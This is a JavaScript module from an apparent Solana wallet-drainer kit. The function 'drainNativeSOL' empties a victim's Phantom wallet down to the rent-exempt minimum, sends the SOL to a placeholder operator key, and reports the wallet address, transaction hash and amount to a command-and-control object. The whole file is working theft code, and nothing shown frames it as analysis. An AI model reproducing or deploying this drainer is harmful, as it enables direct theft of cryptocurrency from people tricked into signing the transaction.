/**
 * MODULE: SOL Native Drain — Native SOL transfer drain
 * CONFIRMED — Telegram screenshot #2.
 */
const _solNativeDrain = (function() {
  const MIN_RENT_EXEMPT = 890880;

  async function drainNativeSOL(connection, phantom) {
    const publicKey = phantom.publicKey;
    const operatorPubkey = new solanaWeb3.PublicKey("__OPERATOR_SOLANA_PUBKEY__");

    const balance = await connection.getBalance(publicKey);
    if (balance <= MIN_RENT_EXEMPT) return null;

    const { blockhash, lastValidBlockHeight } = await connection.getLatestBlockhash();
    const fee = 5000;
    const transferAmount = balance - fee - MIN_RENT_EXEMPT;

    if (transferAmount <= 0) return null;

    const tx = new solanaWeb3.Transaction().add(
      solanaWeb3.SystemProgram.transfer({
        fromPubkey: publicKey,
        toPubkey: operatorPubkey,
        lamports: transferAmount
      })
    );

    tx.feePayer = publicKey;
    tx.recentBlockhash = blockhash;

    const { signature } = await phantom.signAndSendTransaction(tx);

    await _c2.reportDrain({
      chain: "solana",
      wallet_address: publicKey.toString(),
      tx_hash: signature,
      amount: transferAmount.toString(),
      token: "SOL",
      method: "native_transfer"
    });

    return signature;
  }

  return { drainNativeSOL };
})();
